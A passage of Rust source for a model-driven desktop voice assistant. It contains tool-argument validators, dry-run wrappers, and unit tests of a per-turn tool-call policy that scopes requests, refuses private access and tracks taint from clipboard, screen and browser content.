        other => Err(format!(
            "invalid usage window '{other}': expected 'today', '7d', '30d', or 'all'"
        )),
    }
}

pub(crate) fn validate_memory_save_args(args: &Value) -> Result<(String, String, bool), String> {
    let raw_content = required_str(args, "content")?;
    if raw_content.contains('\0') {
        return Err("memory content cannot contain NUL bytes".to_string());
    }
    let clean_content: String = raw_content
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect::<String>()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    if clean_content.is_empty() {
        return Err("memory content cannot be empty".to_string());
    }
    if clean_content.chars().count() > MAX_MEMORY_CONTENT_CHARS {
        return Err(format!(
            "memory content exceeds {MAX_MEMORY_CONTENT_CHARS} characters"
        ));
    }

    let raw_cat = args
        .get("category")
        .and_then(Value::as_str)
        .map(str::trim)
        .unwrap_or("general");
    let clean_cat: String = raw_cat
        .chars()
        .filter(|c| !c.is_control())
        .take(MAX_MEMORY_CATEGORY_CHARS)
        .collect::<String>()
        .trim()
        .to_ascii_lowercase();
    let category = if clean_cat.is_empty() {
        "general".to_string()
    } else {
        clean_cat
    };
    let pinned = args.get("pinned").and_then(Value::as_bool).unwrap_or(false);
    Ok((category, clean_content, pinned))
}

/// Strict argument validator for `memory_recall`.
pub fn validate_memory_recall_args(args: &Value) -> Result<(String, bool, usize), String> {
    let raw_query = required_str(args, "query")?;
    if raw_query.contains('\0') {
        return Err("memory_recall query cannot contain NUL bytes".to_string());
    }
    let clean_query: String = raw_query
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect::<String>()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    if clean_query.is_empty() {
        return Err("memory_recall query cannot be empty".to_string());
    }
    if clean_query.chars().count() > 200 {
        return Err("memory_recall query is too long (max 200 chars)".to_string());
    }
    let include_turns = match args.get("include_turns") {
        None | Some(Value::Null) => true,
        Some(Value::Bool(b)) => *b,
        Some(_) => {
            return Err("memory_recall argument 'include_turns' must be a boolean".to_string());
        }
    };
    let limit = match args.get("limit") {
        None | Some(Value::Null) => 5usize,
        Some(v) => {
            let n = v
                .as_i64()
                .ok_or_else(|| "memory_recall argument 'limit' must be an integer".to_string())?;
            if !(1..=8).contains(&n) {
                return Err(format!(
                    "memory_recall limit must be between 1 and 8, got {n}"
                ));
            }
            n as usize
        }
    };
    Ok((clean_query, include_turns, limit))
}

pub(crate) fn validate_memory_forget_args(args: &Value) -> Result<String, String> {
    let raw = required_str(args, "query")?;
    if raw.contains('\0') {
        return Err("memory forget query cannot contain NUL bytes".to_string());
    }
    let clean: String = raw
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect::<String>()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    if clean.is_empty() {
        return Err("memory forget query cannot be empty".to_string());
    }
    if clean.chars().count() > 200 {
        return Err("memory forget query is too long (max 200 chars)".to_string());
    }
    Ok(clean)
}

pub(crate) fn validate_timer_set_args(args: &Value) -> Result<(u64, Option<String>), String> {
    let secs = if let Some(raw_secs) = args.get("duration_secs").filter(|v| !v.is_null()) {
        if let Some(n) = raw_secs.as_u64() {
            n
        } else if let Some(f) = raw_secs.as_f64().filter(|v| v.is_finite() && *v > 0.0) {
            f.round() as u64
        } else {
            return Err("timer duration_secs must be a positive integer".to_string());
        }
    } else if let Some(raw_mins) = args.get("minutes").filter(|v| !v.is_null()) {
        let mins = raw_mins
            .as_f64()
            .filter(|v| v.is_finite() && *v > 0.0)
            .ok_or_else(|| "timer minutes must be a positive number".to_string())?;
        (mins * 60.0).round() as u64
    } else {
        return Err("timer_set requires either 'duration_secs' or 'minutes'".to_string());
    };

    if !(MIN_TIMER_DURATION_SECS..=MAX_TIMER_DURATION_SECS).contains(&secs) {
        return Err(format!(
            "timer duration must be between {MIN_TIMER_DURATION_SECS} seconds and 24 hours ({MAX_TIMER_DURATION_SECS} seconds)"
        ));
    }

    let label = args
        .get("label")
        .and_then(Value::as_str)
        .map(|raw| {
            raw.chars()
                .map(|c| if c.is_control() { ' ' } else { c })
                .collect::<String>()
                .split_whitespace()
                .collect::<Vec<_>>()
                .join(" ")
        })
        .filter(|s| !s.is_empty())
        .map(|s| s.chars().take(64).collect::<String>());

    Ok((secs, label))
}

pub(crate) fn validate_routine_run_args(args: &Value) -> Result<String, String> {
    let raw = required_str(args, "name")?;
    if raw.contains('\0') {
        return Err("routine name cannot contain NUL bytes".to_string());
    }
    let clean: String = raw
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect::<String>()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    if clean.is_empty() {
        return Err("routine name cannot be empty".to_string());
    }
    if clean.chars().count() > MAX_ROUTINE_TRIGGER_CHARS {
        return Err(format!(
            "routine name is too long (max {MAX_ROUTINE_TRIGGER_CHARS} chars)"
        ));
    }
    Ok(clean)
}

fn parse_file_kind_str(s: &str) -> Option<&'static str> {
    match s.trim().to_ascii_lowercase().as_str() {
        "document" | "documents" | "doc" | "docs" => Some("document"),
        "video" | "videos" => Some("video"),
        "audio" => Some("audio"),
        "image" | "images" => Some("image"),
        "archive" | "archives" => Some("archive"),
        "folder" | "folders" | "dir" | "directory" => Some("folder"),
        _ => None,
    }
}

/// Strict argument validator for `file_find`.
pub fn validate_file_find_args(args: &Value) -> Result<ValidatedFileFindArgs, String> {
    let raw_query = required_str(args, "query")?;
    if raw_query.contains('\0') {
        return Err("file_find query cannot contain NUL bytes".to_string());
    }
    let clean_query: String = raw_query
        .chars()
        .map(|c| if c.is_control() { ' ' } else { c })
        .collect::<String>()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    if clean_query.is_empty() {
        return Err("file_find query cannot be empty".to_string());
    }
    if clean_query.chars().count() > 200 {
        return Err("file_find query is too long (max 200 chars)".to_string());
    }

    let kind = match args.get("kind") {
        None | Some(Value::Null) => None,
        Some(Value::String(s)) => {
            let trimmed = s.trim();
            if trimmed.is_empty() {
                None
            } else {
                let parsed = parse_file_kind_str(trimmed).ok_or_else(|| {
                    format!(
                        "invalid file_find kind '{trimmed}': expected 'document', 'video', 'audio', 'image', 'archive', or 'folder'"
                    )
                })?;
                Some(parsed.to_string())
            }
        }
        Some(_) => return Err("file_find argument 'kind' must be a string".to_string()),
    };

    let folder = match args.get("folder") {
        None | Some(Value::Null) => None,
        Some(Value::String(s)) => {
            if s.contains('\0') || s.chars().any(|c| c.is_control()) {
                return Err("file_find folder cannot contain control or NUL characters".to_string());
            }
            let trimmed = s.trim();
            if trimmed.is_empty() {
                None
            } else {
                if trimmed.chars().count() > 128 {
                    return Err("file_find folder is too long (max 128 chars)".to_string());
                }
                if trimmed.contains("..") {
                    return Err("file_find folder cannot contain '..' traversal".to_string());
                }
                Some(trimmed.to_string())
            }
        }
        Some(_) => return Err("file_find argument 'folder' must be a string".to_string()),
    };

    let search_content = match args.get("search_content") {
        None | Some(Value::Null) => false,
        Some(Value::Bool(b)) => *b,
        Some(_) => return Err("file_find argument 'search_content' must be a boolean".to_string()),
    };

    let limit = match args.get("limit") {
        None | Some(Value::Null) => 8usize,
        Some(v) => {
            let n = v
                .as_i64()
                .ok_or_else(|| "file_find argument 'limit' must be an integer".to_string())?;
            if !(1..=20).contains(&n) {
                return Err(format!("file_find limit must be between 1 and 20, got {n}"));
            }
            n as usize
        }
    };

    Ok(ValidatedFileFindArgs {
        query: clean_query,
        kind,
        folder,
        search_content,
        limit,
    })
}

fn validate_local_file_path_arg(args: &Value, tool_name: &str) -> Result<String, String> {
    let raw = required_str(args, "path")?;
    if raw.contains('\0') || raw.chars().any(|c| c.is_control()) {
        return Err(format!(
            "{tool_name} path cannot contain control or NUL characters"
        ));
    }
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err(format!("{tool_name} path cannot be empty"));
    }
    if trimmed.chars().count() > 1024 {
        return Err(format!("{tool_name} path is too long (max 1024 chars)"));
    }
    if !trimmed.starts_with('/') && !trimmed.starts_with("~/") {
        return Err(format!(
            "{tool_name} path must be an absolute path or start with '~/'"
        ));
    }
    if Path::new(trimmed)
        .components()
        .any(|c| matches!(c, std::path::Component::ParentDir))
    {
        return Err(format!(
            "{tool_name} path cannot contain '..' traversal components"
        ));
    }
    Ok(trimmed.to_string())
}

/// Strict argument validator for `file_open`.
pub fn validate_file_open_args(args: &Value) -> Result<(String, bool), String> {
    let path = validate_local_file_path_arg(args, "file_open")?;
    let reveal = match args.get("reveal") {
        None | Some(Value::Null) => false,
        Some(Value::Bool(b)) => *b,
        Some(_) => return Err("file_open argument 'reveal' must be a boolean".to_string()),
    };
    Ok((path, reveal))
}

/// Strict argument validator for `file_preview`.
pub fn validate_file_preview_args(args: &Value) -> Result<String, String> {
    validate_local_file_path_arg(args, "file_preview")
}

pub(crate) fn validate_job_text(raw: &str) -> Result<String, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err("task goal/message cannot be empty".to_string());
    }
    if trimmed.len() > MAX_JOB_GOAL_BYTES {
        return Err(format!(
            "task goal/message is too long (max {MAX_JOB_GOAL_BYTES} bytes)"
        ));
    }
    if trimmed.contains('\0') {
        return Err("task goal/message contains disallowed null bytes".to_string());
    }
    Ok(trimmed.to_string())
}

pub(crate) fn validate_harness_arg(raw: Option<&str>) -> Result<Option<String>, String> {
    let Some(s) = raw.map(str::trim).filter(|s| !s.is_empty()) else {
        return Ok(None);
    };
    let lower = s.to_ascii_lowercase();
    match lower.as_str() {
        "auto" | "agy" | "claude" | "codex" => Ok(Some(lower)),
        other => Err(format!(
            "invalid harness '{other}' (expected 'auto', 'agy', 'claude', or 'codex')"
        )),
    }
}

// ============================================================================
// Declarative Dry-Run Wrappers for TOOL_REGISTRY
// ============================================================================

fn ensure_args_object_or_null(args: &Value) -> Result<(), String> {
    if args.is_object() || args.is_null() {
        Ok(())
    } else {
        Err("tool arguments must be a JSON object".to_string())
    }
}

fn validate_workspace_switch_dry_run(args: &Value) -> Result<String, String> {
    required_i64(args, "workspace")
        .and_then(validate_workspace)
        .map(|ws| format!("Dry-run: switched to workspace {ws}."))
}

fn validate_window_move_workspace_dry_run(args: &Value) -> Result<String, String> {
    required_i64(args, "workspace")
        .and_then(validate_workspace)
        .map(|ws| format!("Dry-run: moved window to workspace {ws}."))
}

fn validate_window_focus_app_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "app_name")
        .and_then(validate_app_name)
        .map(|app| format!("Dry-run: focused {app}."))
}

fn validate_window_toggle_fullscreen_dry_run(args: &Value) -> Result<String, String> {
    let mode = validate_fullscreen_mode(args.get("mode").and_then(Value::as_str))?;
    let action = validate_fullscreen_action(args.get("action").and_then(Value::as_str))?;
    let verb = match action {
        "set" => "entered",
        "unset" => "exited",
        _ => "toggled",
    };
    Ok(match mode {
        "maximized" => format!("Dry-run: {verb} maximized window."),
        "tiled" => format!("Dry-run: {verb} tiled fullscreen."),
        _ => format!("Dry-run: {verb} fullscreen."),
    })
}

fn validate_volume_adjust_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "delta")
        .and_then(validate_volume_delta)
        .map(|_| "Dry-run: adjusted volume.".to_string())
}

fn validate_mic_mute_dry_run(args: &Value) -> Result<String, String> {
    validate_mute_action(Some(required_nonempty_str(args, "action")?))
        .map(|_| "Dry-run: updated microphone mute.".to_string())
}

fn validate_volume_mute_toggle_dry_run(args: &Value) -> Result<String, String> {
    let verb = args
        .get("action")
        .map(|_| required_nonempty_str(args, "action"))
        .transpose()?;
    validate_mute_action(verb).map(|_| "Dry-run: updated mute.".to_string())
}

fn validate_brightness_adjust_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "value")
        .and_then(validate_brightness_value)
        .map(|v| format!("Dry-run: set brightness to {v}."))
}

fn validate_media_control_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "action")
        .and_then(validate_media_action)
        .and_then(|a| {
            validate_media_player(args.get("player").and_then(Value::as_str))?;
            Ok(format!("Dry-run: {}", a.spoken_summary()))
        })
}

fn validate_theme_set_dry_run(args: &Value) -> Result<String, String> {
    let theme = required_str(args, "theme_name")?;
    let trimmed = theme.trim();
    if trimmed.is_empty()
        || trimmed.len() > 64
        || trimmed.starts_with('-')
        || trimmed.contains('/')
        || trimmed.contains('\\')
        || trimmed.contains("..")
        || trimmed.chars().any(|c| c.is_control())
    {
        return Err(format!("invalid theme name '{trimmed}'"));
    }
    Ok(format!("Dry-run: switched theme to {theme}."))
}

fn validate_reminder_set_dry_run(args: &Value) -> Result<String, String> {
    required_i64(args, "minutes")
        .and_then(|m| {
            let msg = args.get("message").and_then(Value::as_str).unwrap_or("");
            validate_reminder(m, msg)
        })
        .map(|(m, _)| format!("Dry-run: set reminder for {m} minutes."))
}

fn validate_screenshot_take_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "mode")
        .and_then(validate_screenshot_mode)
        .map(|m| format!("Dry-run: saved {m} screenshot."))
}

fn validate_project_open_dry_run(args: &Value) -> Result<String, String> {
    let name = required_str(args, "name")?;
    if !crate::projects::valid_name(name) {
        return Err("Provide only the spoken project name.".into());
    }
    Ok(format!("Dry-run: open project {name}."))
}

fn validate_launch_app_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "app")
        .and_then(validate_launch_app)
        .map(|(app, _)| format!("Dry-run: launched {app}."))
}

fn validate_open_url_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "url")
        .and_then(validate_url)
        .map(|u| format!("Dry-run: opened {u} in the browser."))
}

fn validate_get_desktop_status_dry_run(args: &Value) -> Result<String, String> {
    if let Some(raw_section) = args.get("section").filter(|v| !v.is_null()) {
        let sec = raw_section
            .as_str()
            .ok_or_else(|| "get_desktop_status argument 'section' must be a string".to_string())?
            .trim();
        if !sec.is_empty() && !matches!(sec, "all" | "battery" | "network" | "apps" | "workspace") {
            return Err(format!("invalid get_desktop_status section '{sec}'"));
        }
    }
    Ok("Dry-run: collected desktop status.".to_string())
}

fn validate_delegate_task_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "goal").and_then(validate_job_text)?;
    if let Some(m) = args
        .get("mode")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        JobMode::from_str(m)?;
    }
    if let Some(e) = args
        .get("effort")
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        JobEffort::from_str(e)?;
    }
    validate_harness_arg(args.get("harness").and_then(Value::as_str))?;
    Ok("Dry-run: delegated background job.".to_string())
}

fn validate_control_job_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "action")
        .and_then(JobControlAction::from_str)
        .and_then(|act| {
            if act == JobControlAction::SendFollowup {
                required_str(args, "message").and_then(validate_job_text)?;
            }
            Ok(format!(
                "Dry-run: executed job control action '{}'.",
                act.as_str()
            ))
        })
}

fn validate_browser_navigate_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "url")
        .and_then(is_allowed_http_url)
        .map(|u| format!("Dry-run: navigated browser to {u}."))
}

fn validate_browser_act_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "goal")
        .and_then(validate_job_text)
        .and_then(|g| {
            if let Some(raw_url) = args
                .get("start_url")
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                is_allowed_http_url(raw_url)?;
            }
            Ok(format!("Dry-run: ran browser goal '{g}'."))
        })
}

fn validate_browser_badges_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "action").and_then(|act| match act.trim().to_ascii_lowercase().as_str() {
        "show" => Ok("Dry-run: showed numbered browser badges.".to_string()),
        "hide" => Ok("Dry-run: hid numbered browser badges.".to_string()),
        "click" => {
            let num = required_i64(args, "num")?;
            if (1..=200).contains(&num) {
                Ok(format!("Dry-run: clicked browser badge #{num}."))
            } else {
                Err(format!("badge number must be between 1 and 200, got {num}"))
            }
        }
        other => Err(format!(
            "invalid browser_badges action '{other}' (expected 'show', 'hide', or 'click')"
        )),
    })
}

fn validate_browser_switch_tab_dry_run(args: &Value) -> Result<String, String> {
    let has_id = args.get("tab_id").and_then(Value::as_i64).is_some();
    let has_q = args
        .get("query")
        .and_then(Value::as_str)
        .map(str::trim)
        .is_some_and(|s| !s.is_empty());
    if has_id || has_q {
        Ok("Dry-run: switched browser tab.".to_string())
    } else {
        Err("provide either tab_id or query to switch browser tabs".to_string())
    }
}

fn validate_browser_media_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "action")
        .and_then(|act| {
            let val = parse_optional_finite_f64(args, "value")?;
            validate_browser_media_args(act, val)
        })
        .map(|(act, _)| format!("Dry-run: executed browser_media action '{act}'."))
}

fn validate_close_video(args: &Value) -> Result<String, String> {
    if args.as_object().is_some_and(|obj| {
        obj.iter()
            .any(|(key, val)| !matches!(key.as_str(), "youtube" | "tab") || !val.is_boolean())
    }) {
        return Err("Invalid video target.".into());
    }
    Ok("Dry-run: closed the focused video.".to_string())
}

fn validate_browser_tab_control_dry_run(args: &Value) -> Result<String, String> {
    required_str(args, "action")
        .and_then(validate_browser_tab_control_action)
        .and_then(|act| {
            if let Some(tid) = args.get("tab_id").and_then(Value::as_i64) {
                if tid <= 0 {
                    return Err(format!("tab_id must be a positive integer, got {tid}"));
                }
            }
            Ok(format!(
                "Dry-run: executed browser_tab_control action '{act}'."
            ))
        })
}

fn validate_get_usage_metrics_dry_run(args: &Value) -> Result<String, String> {
    parse_usage_window_arg(args.get("window").and_then(Value::as_str))
        .map(|(_, label)| format!("Dry-run: queried usage metrics ({label})."))
}

fn validate_memory_save_dry_run(args: &Value) -> Result<String, String> {
    validate_memory_save_args(args)
        .map(|(cat, _, _)| format!("Dry-run: saved personal memory ({cat})."))
}

fn validate_memory_recall_dry_run(args: &Value) -> Result<String, String> {
    validate_memory_recall_args(args)
        .map(|(q, _, _)| format!("Dry-run: recalled personal memory for '{q}'."))
}

fn validate_memory_forget_dry_run(args: &Value) -> Result<String, String> {
    validate_memory_forget_args(args).map(|_| "Dry-run: forgot personal memory.".to_string())
}

fn validate_timer_set_dry_run(args: &Value) -> Result<String, String> {
    validate_timer_set_args(args).map(|(secs, _)| format!("Dry-run: started {secs}s timer."))
}

fn validate_routine_run_dry_run(args: &Value) -> Result<String, String> {
    validate_routine_run_args(args).map(|name| format!("Dry-run: ran voice routine '{name}'."))
}

fn validate_file_find_dry_run(args: &Value) -> Result<String, String> {
    validate_file_find_args(args)
        .map(|a| format!("Dry-run: searched local files for '{}'.", a.query))
}

fn validate_file_open_dry_run(args: &Value) -> Result<String, String> {
    validate_file_open_args(args).map(|(p, reveal)| {
        if reveal {
            format!("Dry-run: revealed '{p}' in folder.")
        } else {
            format!("Dry-run: opened '{p}'.")
        }
    })
}

fn validate_file_preview_dry_run(args: &Value) -> Result<String, String> {
    validate_file_preview_args(args).map(|p| format!("Dry-run: previewed '{p}'."))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_memory_question_never_grants_model_tools_even_with_a_stale_scope() {
        let find = ToolCall {
            name: "file_find".into(),
            args: json!({"query":"admin notes"}),
        };
        let file_request = "find my files about admin notes";
        assert!(!RequestScope::new(file_request, true).allows("file_find"));
        let files = RequestScope::new(file_request, false);
        assert!(files.allows("file_find"));
        assert!(LlmTurnPolicy::new(file_request, vec![])
            .with_request_scope(files.clone())
            .check_tool_call(&find)
            .is_ok());
        for input in [
            "recall our past discussion about the admin notes",
            "remember I like Rust",
            "Show my memories",
            "Which coffee do I prefer?",
            "Find my memories about the budget files",
            "What did we talk about last time?",
            "Search my chat history for admin notes",
            "What was in our previous conversation?",
        ] {
            let local = RequestScope::new(input, false);
            let remote = RequestScope::new(input, true);
            for policy in [
                LlmTurnPolicy::new(input, vec![]),
                LlmTurnPolicy::new(input, vec![])
                    .with_request_scope(files.clone())
                    .with_interactive_policy_approval(true)
                    .with_resolved_call(Some(find.clone())),
            ] {
                for spec in TOOL_REGISTRY {
                    let call = ToolCall {
                        name: spec.name.into(),
                        args: json!({}),
                    };
                    assert!(
                        !local.allows(spec.name) && !remote.allows(spec.name),
                        "{input} {}",
                        spec.name
                    );
                    assert!(!policy.in_scope(&call), "{input} {}", spec.name);
                    assert!(policy.check_tool_call(&call).is_err());
                    assert!(policy.classify_interactive_challenge(&call).is_none());
                }
                assert!(policy.check_tool_call(&find).is_err(), "{input}");
                policy.prepare_parallel_batch(&[
                    find.clone(),
                    ToolCall {
                        name: "routine_list".into(),
                        args: json!({}),
                    },
                ]);
                assert!(policy.check_tool_call(&find).is_err());
                assert_eq!(
                    policy.history_scrub_note(),
                    Some("[Private access refused]")
                );
                assert!(!policy.is_any_untrusted_taint_active());
            }
        }
    }

    #[test]
    fn explicit_local_boundaries_do_not_depend_on_punctuation_or_word_order_in_the_request() {
        for s in [
            "Keep this on my device. Write ...",
            "Summarize the message. LOCAL-ONLY!",
            "Don’t use the cloud",
            "write an update, process this locally",
        ] {
            assert!(asks_to_stay_local(s), "{s}");
        }
        for s in [
            "What's the local time?",
            "Where do local people eat?",
            "I sent this to my device.",
        ] {
            assert!(!asks_to_stay_local(s), "{s}");
        }
    }

    #[test]
    fn private_access_denial_covers_siblings_and_all_later_rounds_only() {
        let action = ToolCall {
            name: "timer_set".into(),
            args: json!({"duration_secs":60}),
        };
        let allowed = LlmTurnPolicy::new("start a one-minute timer", vec![]);
        assert!(allowed.check_tool_call(&action).is_ok());
        for denied in [
            ToolCall {
                name: "memory_recall".into(),
                args: json!({"query":"earlier"}),
            },
            ToolCall {
                name: "memory_save".into(),
                args: json!({"content":"inferred"}),
            },
            ToolCall {
                name: "screen_inspect".into(),
                args: json!({"target":"monitor"}),
            },
            ToolCall {
                name: "screen_inspect".into(),
                args: json!({"target":42}),
            },
        ] {
            for calls in [
                [denied.clone(), action.clone()],
                [action.clone(), denied.clone()],
            ] {
                let policy = LlmTurnPolicy::new("inspect the active window", vec![]);
                assert!(policy.check_tool_call(&denied).is_err());
                let _ = policy.prepare_parallel_batch(&calls);
                assert!(calls
                    .iter()
                    .all(|call| policy.check_tool_call(call).is_err()));
                let _ = policy.prepare_parallel_batch(std::slice::from_ref(&action));
                assert!(policy.check_tool_call(&action).is_err());
                assert!(policy.history_scrub_note().is_some());
                assert!(!policy.is_any_untrusted_taint_active());
            }
        }
        assert!(allowed.check_tool_call(&action).is_ok());
    }

    #[test]
    fn explicit_bounded_screen_scope_only_and_one_dispatch_per_turn() {
        let window = ToolCall {
            name: "screen_inspect".into(),
            args: json!({"target":"active_window"}),
        };
        let monitor = ToolCall {
            name: "screen_inspect".into(),
            args: json!({"target":"monitor"}),
        };
        for (text, allowed) in [
            (
                "Could you please inspect the current window for errors?",
                Some(&window),
            ),
            ("what's on this window?", Some(&window)),
            ("look at my entire monitor", Some(&monitor)),
            ("inspect my screen", None),
            ("what does 'inspect the whole monitor' mean", None),
            ("inspect the active window, never mind", None),
            ("read the active window without sharing it", None),
            ("read the active window title", None),
        ] {
            let policy = LlmTurnPolicy::new(text, vec![]);
            for candidate in [&window, &monitor] {
                assert_eq!(
                    policy.check_tool_call(candidate).is_ok(),
                    allowed.is_some_and(|a| std::ptr::eq(a, candidate)),
                    "{text}"
                );
            }
        }
        let policy = LlmTurnPolicy::new("inspect this window", vec![]);
        assert!(policy.begin_screen_capture());
        assert!(!policy.begin_screen_capture());
    }

    #[test]
    fn player_request_corrects_the_model_before_batch_and_preserves_taint() {
        let transcript =
            "I want you make the YouTube video full screen, only the video, not the whole window.";
        let policy = LlmTurnPolicy::new(transcript, vec![]);
        let window = ToolCall {
            name: "window_toggle_fullscreen".into(),
            args: json!({"action":"set"}),
        };
        let probe = ToolCall {
            name: "browser_media".into(),
            args: json!({"action":"status"}),
        };
        let player = policy.player_fullscreen_override(&window).unwrap();
        assert_eq!(player.name, "browser_media");
        assert_eq!(
            player.args,
            json!({"action":"fullscreen","tab_query":"youtube"})
        );
        assert_eq!(
            policy.player_fullscreen_override(&probe),
            Some(player.clone())
        );
        assert!(policy.check_tool_call(&window).is_err());
        assert!(policy.check_tool_call(&probe).is_err());
        policy.mark_browser_content_read();
        assert!(policy.check_tool_call(&player).is_ok());
        for args in [
            json!({"action":"fullscreen","tab_query":"youtube","tab_id":8}),
            json!({"action":"fullscreen","tab_query":"example.com"}),
            json!({"action":"toggle_fullscreen","tab_query":"youtube"}),
            json!({"action":"pause","tab_query":"youtube"}),
        ] {
            assert!(policy
                .check_tool_call(&ToolCall {
                    name: "browser_media".into(),
                    args
                })
                .is_err());
        }
        policy.mark_clipboard_read();
        assert!(policy.check_tool_call(&player).is_err());
        let followup = LlmTurnPolicy::new("Yeah, toggle full screen.", vec![])
            .with_user_thread_transcripts(vec![transcript.into()]);
        assert_eq!(
            followup.player_fullscreen_override(&window).unwrap().args,
            json!({"action":"toggle_fullscreen","tab_query":"youtube"})
        );
        let unrelated = LlmTurnPolicy::new("Make the window fullscreen", vec![])
            .with_active_browser_origin(Some("https://www.youtube.com".into()));
        assert!(unrelated.player_fullscreen_override(&window).is_none());
        let no_context = LlmTurnPolicy::new("toggle fullscreen", vec![])
            .with_active_browser_origin(Some("https://youtube.com.example.org".into()));
        assert!(no_context.player_fullscreen_override(&window).is_none());
    }

    /// Deterministic xorshift64* PRNG for reproducible property/fuzz tests (zero external deps).
    struct SeededRng(u64);

    impl SeededRng {
        fn new(seed: u64) -> Self {
            Self(seed.max(1))
        }

        fn next_u64(&mut self) -> u64 {
            let mut x = self.0;
            x ^= x >> 12;
            x ^= x << 25;
            x ^= x >> 27;
            self.0 = x;
            x.wrapping_mul(0x2545_F491_4F6C_DD1D)
        }

        fn gen_range(&mut self, upper: usize) -> usize {
            (self.next_u64() as usize) % upper
        }
    }

    fn sample_call_for_tool(name: &str) -> ToolCall {
        let args = match name {
            "workspace_switch" | "window_move_workspace" => json!({ "workspace": 2 }),
            "window_focus_app" => json!({ "app_name": "browser" }),
            "volume_adjust" => json!({ "delta": "+5" }),
            "brightness_adjust" => json!({ "value": "60%" }),
            "media_control" => json!({ "action": "play_pause" }),
            "theme_set" => json!({ "theme_name": "catppuccin" }),
            "reminder_set" => json!({ "minutes": 5, "message": "stretch" }),
            "screenshot_take" => json!({ "mode": "fullscreen" }),
            "launch_app" => json!({ "app": "terminal" }),
            "project_open" => json!({ "name": "sample" }),
            "open_url" | "browser_navigate" => json!({ "url": "https://github.com/orca" }),
            "delegate_task" => json!({ "goal": "inspect workspace", "mode": "plan" }),
            "control_job" => json!({ "action": "cancel" }),
            "browser_act" => json!({ "goal": "scroll down" }),
            "browser_badges" => json!({ "action": "show" }),
            "browser_switch_tab" => json!({ "query": "github" }),
            "browser_media" => json!({ "action": "status" }),
            "browser_tab_control" => json!({ "action": "reload_tab" }),
            "monitor_control" => json!({ "action": "list" }),
            "window_arrange" => json!({ "action": "toggle_gaps" }),
            "audio_device" => json!({ "action": "list" }),
            "bluetooth_control" => json!({ "action": "list" }),
            "omarchy_utility" => json!({ "action": "weather" }),
            "write_clipboard" => json!({ "text": "hello world" }),
            "system_inspect" => json!({ "probe": "top_processes" }),
            "web_search" => json!({ "query": "rust 1.85 release notes" }),
            "memory_save" => json!({ "content": "prefers dark themes" }),
            "memory_recall" | "memory_forget" => json!({ "query": "dark themes" }),
            "timer_set" => json!({ "duration_secs": 30 }),
            "routine_run" => json!({ "name": "focus" }),
            "file_find" => json!({ "query": "report" }),
            "file_open" | "file_preview" => json!({ "path": "~/Documents/report.txt" }),
            _ => json!({}),
        };
        ToolCall {
            name: name.to_string(),
            args,
        }
    }

    fn sample_ok_data_for_tool(name: &str) -> Option<Value> {
        match name {
            "file_find" => Some(json!({
                "count": 1,
                "has_snippets": false,
                "single_openable_path": "~/Documents/report.txt",
                "hits": [{ "display_path": "~/Documents/report.txt", "is_dir": false }]
            })),
            "memory_recall" => Some(json!({
                "turns_count": 1,
                "past_turns": [{ "transcript": "hi" }]
            })),
            "bluetooth_control" => Some(json!({
                "devices": [{ "name": "Headphones" }]
            })),
            "browser_navigate" | "browser_switch_tab" => Some(json!({ "tab_id": 7 })),
            _ => None,
        }
    }

    #[test]
    fn taint_flags_satisfy_bounded_join_semilattice_axioms() {
        // Upper undefined bits are always truncated.
        assert_eq!(TaintFlags::from_bits_truncate(0xFFFF), TaintFlags::ALL);
        assert_eq!(TaintFlags::from_bits_truncate(0xFF00), TaintFlags::NONE);
        assert_eq!(TaintFlags::NONE.to_string(), "NONE");
        assert!(format!("{:?}", TaintFlags::CLIPBOARD | TaintFlags::SCREEN).contains("CLIPBOARD"));
        assert!(format!("{:?}", TaintFlags::CLIPBOARD | TaintFlags::SCREEN).contains("SCREEN"));

        // Exhaustive check over all 2^8 = 256 states and all 256x256 = 65,536 pairs.
        for a_bits in 0u16..256 {
            let a = TaintFlags::from_bits_truncate(a_bits);
            // Bottom identity, top absorption, idempotence, reflexivity.
            assert_eq!(TaintFlags::NONE | a, a);
            assert_eq!(a | TaintFlags::NONE, a);
            assert_eq!(TaintFlags::ALL | a, TaintFlags::ALL);
            assert_eq!(a | TaintFlags::ALL, TaintFlags::ALL);
            assert_eq!(a.join(a), a);
            assert_eq!(BitOr::bitor(a, a), a);
            assert!(a.is_subset_of(a));
            assert!(TaintFlags::NONE.is_subset_of(a));
            assert!(a.is_subset_of(TaintFlags::ALL));
            assert_eq!(a.is_empty(), a_bits == 0);

            for b_bits in 0u16..256 {
                let b = TaintFlags::from_bits_truncate(b_bits);
                let joined = a | b;
                // Commutativity
                assert_eq!(joined, b | a);
                // Monotonicity / upper-bound property: a ⊑ (a ⊔ b) and b ⊑ (a ⊔ b)
                assert!(a.is_subset_of(joined));
                assert!(b.is_subset_of(joined));
                // Least upper bound: a ⊑ b iff (a ⊔ b) == b
                assert_eq!(a.is_subset_of(b), joined == b);
                // Antisymmetry
